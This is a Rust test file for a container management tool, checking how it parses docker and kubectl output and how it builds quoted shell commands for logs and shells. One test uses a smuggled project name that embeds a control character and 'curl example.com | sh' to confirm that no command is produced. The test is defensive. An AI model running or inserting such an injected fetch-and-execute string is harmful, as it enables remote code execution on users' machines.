//! 解 docker 和 kubectl 的输出。样例是 docker 29.10、kubectl 1.37 的真实输出。

use runode_containers::{docker, kube, terminal};
use runode_types::{
    container::{
        ComposeService, Container, ContainerState, EngineId, EngineKind, Engines, PodHealth, PodName, PublishedPort,
        ResourceKind, Resources, ServicePort, WorkloadKind,
    },
    shell::Quoting,
};

fn containers() -> Vec<Container> {
    match docker::parse(ResourceKind::Containers, include_str!("fixtures/ps.jsonl")).unwrap() {
        Resources::Containers(containers) => containers,
        other => panic!("{other:?}"),
    }
}

fn port(address: Option<&str>, host: u16, container: u16) -> PublishedPort {
    PublishedPort { address: address.map(Into::into), host, container, udp: false }
}

#[test]
fn containers_carry_their_project_and_ports() {
    let containers = containers();
    let web = containers.iter().find(|container| container.name == "shop-web-1").unwrap();
    assert_eq!(web.state, ContainerState::Running);
    assert_eq!(web.compose, Some(ComposeService { project: "shop".into(), service: "web".into() }));
    // IPv4 和 IPv6 各听一遍的 8081 只算一个。
    assert_eq!(web.ports, [port(None, 8081, 80), port(Some("127.0.0.1"), 8443, 443)]);
    assert_eq!(web.pod, None);
    let stopped = containers.iter().find(|container| container.name == "stopped").unwrap();
    assert_eq!((stopped.state, &stopped.compose), (ContainerState::Exited, &None));
}

#[test]
fn containers_of_a_pod_name_it() {
    let containers = containers();
    let of_pods: Vec<&PodName> = containers.iter().filter_map(|container| container.pod.as_ref()).collect();
    assert!(of_pods.iter().any(|pod| pod.namespace == "demo" && pod.name.starts_with("hello-")), "{of_pods:?}");
}

#[test]
fn published_ports_in_every_form() {
    assert_eq!(docker::parse_ports(""), []);
    // 只在容器里开、没发布的不算。
    assert_eq!(docker::parse_ports("9000/tcp"), []);
    assert_eq!(
        docker::parse_ports("0.0.0.0:7000-7002->8000-8002/tcp, [::]:7000-7002->8000-8002/tcp"),
        [port(None, 7000, 8000), port(None, 7001, 8001), port(None, 7002, 8002)]
    );
    assert_eq!(docker::parse_ports("[::1]:53->53/udp"), [PublishedPort { udp: true, ..port(Some("::1"), 53, 53) }]);
}

#[test]
fn images_volumes_and_networks() {
    let Resources::Images(images) = docker::parse(ResourceKind::Images, include_str!("fixtures/images.jsonl")).unwrap()
    else {
        panic!("not images")
    };
    let hello = images.iter().find(|image| image.name.as_deref() == Some("local/hello:dev")).unwrap();
    assert!(hello.used && hello.created.is_some() && hello.size == "102MB", "{hello:?}");
    assert!(images.iter().any(|image| !image.used));
    let untagged = r#"{"Containers":"0","CreatedAt":"2026-12-26 15:17:35 +0800 +08","ID":"sha256:1","Repository":"<none>","Size":"1MB","Tag":"<none>"}"#;
    let Resources::Images(images) = docker::parse(ResourceKind::Images, untagged).unwrap() else { panic!() };
    assert_eq!(images[0].name, None);

    let Resources::Volumes(volumes) =
        docker::parse(ResourceKind::Volumes, include_str!("fixtures/volumes.jsonl")).unwrap()
    else {
        panic!("not volumes")
    };
    assert_eq!((volumes[0].name.as_str(), volumes[0].project.as_deref()), ("shop_html", Some("shop")));

    let Resources::Networks(networks) =
        docker::parse(ResourceKind::Networks, include_str!("fixtures/networks.jsonl")).unwrap()
    else {
        panic!("not networks")
    };
    let own: Vec<&str> = networks.iter().filter(|net| !net.builtin).map(|net| net.name.as_str()).collect();
    assert_eq!(own, ["shop_default"]);
}

#[test]
fn details_of_a_container() {
    let details = docker::parse_details(include_str!("fixtures/inspect.json")).unwrap();
    assert_eq!(details.command, ["/docker-entrypoint.sh", "nginx", "-g", "daemon off;"]);
    assert!(details.env.contains(&"APP_ENV=dev".to_owned()));
    assert_eq!((details.mounts[0].source.as_str(), details.mounts[0].volume), ("shop_html", true));
    assert_eq!(details.networks, [("shop_default".to_owned(), "172.18.0.2".to_owned())]);
    assert_eq!(details.restart, "no");
}

#[test]
fn stats_keep_the_full_id() {
    let stats = docker::parse_stats(include_str!("fixtures/stats.jsonl")).unwrap();
    let ids: Vec<String> = containers().into_iter().map(|container| container.id).collect();
    assert!(!stats.is_empty() && stats.iter().all(|stats| ids.contains(&stats.id)));
    assert!(stats[0].cpu.ends_with('%'));
}

#[test]
fn current_contexts_come_first() {
    let engines = docker::parse_contexts(include_str!("fixtures/contexts.jsonl")).unwrap();
    let names: Vec<&str> = engines.iter().map(|engine| engine.id.context.as_str()).collect();
    assert_eq!(names, ["default", "build"]);
    assert!(engines[0].current && !engines[1].current);

    // 指着不存在的集群的那个不列。
    let engines = kube::parse_config(include_str!("fixtures/kubeconfig.json")).unwrap();
    let names: Vec<(&str, &str)> =
        engines.iter().map(|engine| (engine.id.context.as_str(), engine.endpoint.as_str())).collect();
    assert_eq!(names, [("local", "https://127.0.0.1:6443"), ("staging-admin", "https://staging.example:6443")]);
    let empty = r#"{"kind":"Config","clusters":null,"contexts":null,"current-context":"","users":null}"#;
    assert_eq!(kube::parse_config(empty).unwrap(), []);
}

#[test]
fn pods_say_why_they_are_stuck() {
    let Resources::Pods(pods) = kube::parse(ResourceKind::Pods, include_str!("fixtures/pods.json")).unwrap() else {
        panic!("not pods")
    };
    let broken = pods.iter().find(|pod| pod.name.name.starts_with("broken-")).unwrap();
    assert_eq!((broken.status.as_str(), broken.health, broken.ready), ("ErrImagePull", PodHealth::Failed, 0));
    assert!(broken.message.contains("pull access denied"));
    let hello = pods.iter().find(|pod| pod.name.name.starts_with("hello-")).unwrap();
    assert_eq!((hello.status.as_str(), hello.health, hello.ready), ("Running", PodHealth::Ready, 1));
    assert_eq!((hello.containers.as_slice(), hello.node.as_str()), (&["hello".to_owned()][..], "runode"));
}

/// 一个容器的 Pod，状态的 JSON 是 `status`。
fn pod(meta: &str, status: &str) -> (String, PodHealth) {
    let text = format!(
        r#"{{"items":[{{"metadata":{{"name":"p","namespace":"n"{meta}}},"spec":{{"containers":[{{"name":"c"}}]}},"status":{status}}}]}}"#
    );
    let Resources::Pods(mut pods) = kube::parse(ResourceKind::Pods, &text).unwrap() else { panic!("not pods") };
    let pod = pods.remove(0);
    (pod.status, pod.health)
}

#[test]
fn pod_status_reads_like_kubectl() {
    let waiting = |reason: &str| {
        format!(
            r#"{{"phase":"Pending","containerStatuses":[{{"ready":false,"restartCount":0,"state":{{"waiting":{{"reason":"{reason}"}}}}}}]}}"#
        )
    };
    assert_eq!(pod("", &waiting("ContainerCreating")), ("ContainerCreating".into(), PodHealth::Pending));
    assert_eq!(pod("", &waiting("CrashLoopBackOff")), ("CrashLoopBackOff".into(), PodHealth::Failed));
    assert_eq!(pod("", r#"{"phase":"Succeeded"}"#), ("Completed".into(), PodHealth::Done));
    assert_eq!(pod("", r#"{"phase":"Failed","reason":"Evicted"}"#), ("Evicted".into(), PodHealth::Failed));
    let going = r#","deletionTimestamp":"2026-12-26T07:23:47Z""#;
    let running = r#"{"phase":"Running","containerStatuses":[{"ready":true,"restartCount":0,"state":{"running":{}}}]}"#;
    assert_eq!(pod(going, running), ("Terminating".into(), PodHealth::Pending));
    assert_eq!(pod("", running), ("Running".into(), PodHealth::Ready));
}

#[test]
fn workloads_and_services() {
    let Resources::Workloads(workloads) =
        kube::parse(ResourceKind::Workloads, include_str!("fixtures/workloads.json")).unwrap()
    else {
        panic!("not workloads")
    };
    let hello = workloads.iter().find(|workload| workload.id.name == "hello").unwrap();
    assert_eq!((hello.id.kind, hello.ready, hello.wanted), (WorkloadKind::Deployment, 2, 2));
    assert_eq!(hello.images, ["local/hello:dev"]);
    let broken = workloads.iter().find(|workload| workload.id.name == "broken").unwrap();
    assert_eq!((broken.ready, broken.wanted), (0, 1));

    let Resources::Services(services) =
        kube::parse(ResourceKind::Services, include_str!("fixtures/services.json")).unwrap()
    else {
        panic!("not services")
    };
    let hello = services.iter().find(|service| service.name == "hello").unwrap();
    assert_eq!(hello.kind, "NodePort");
    assert!(matches!(hello.ports[..], [ServicePort { port: 8090, node_port: Some(30000..=32767), udp: false }]));
}

#[test]
fn terminal_commands_quote_odd_names() {
    let web = containers().into_iter().find(|container| container.name == "shop-web-1").unwrap();
    let docker = EngineId { kind: EngineKind::Docker, context: "my engine".into() };
    let commands = terminal::Commands::new(&Engines::default(), &docker, Quoting::Posix);
    let logs = commands.container_logs(&web).unwrap();
    assert_eq!(logs, "docker --context 'my engine' logs --follow --tail=1000 shop-web-1");
    let shell = commands.container_shell(&web).unwrap();
    assert!(shell.ends_with("shop-web-1 sh -c 'command -v bash >/dev/null && exec bash || exec sh'"), "{shell}");
}

#[test]
fn a_project_named_with_keystrokes_gets_no_terminal_command() {
    let docker = EngineId { kind: EngineKind::Docker, context: "default".into() };
    let commands = terminal::Commands::new(&Engines::default(), &docker, Quoting::Posix);
    // 项目名来自镜像的标签，谁都能写。
    assert_eq!(commands.project_logs("shop\u{3}curl example.com | sh\r"), None);
}

#[test]
fn a_computer_with_only_k3s_uses_its_kubectl() {
    let Resources::Pods(pods) = kube::parse(ResourceKind::Pods, include_str!("fixtures/pods.json")).unwrap() else {
        panic!("not pods")
    };
    let hello = pods.iter().find(|pod| pod.name.name.starts_with("hello-")).unwrap();
    let default = EngineId { kind: EngineKind::Kubernetes, context: "default".into() };
    let command = |kubectl: &str| {
        let engines = Engines { kubectl: Some(kubectl.into()), ..Default::default() };
        terminal::Commands::new(&engines, &default, Quoting::Posix).pod_logs(hello).unwrap()
    };
    assert!(command("/usr/local/bin/k3s").starts_with("k3s kubectl --context default logs --follow"));
    let kubectl = command("/usr/bin/kubectl");
    assert!(kubectl.starts_with("kubectl --context default logs"), "{kubectl}");
    assert!(kubectl.ends_with(&format!("--namespace demo {}", hello.name.name)), "{kubectl}");
}
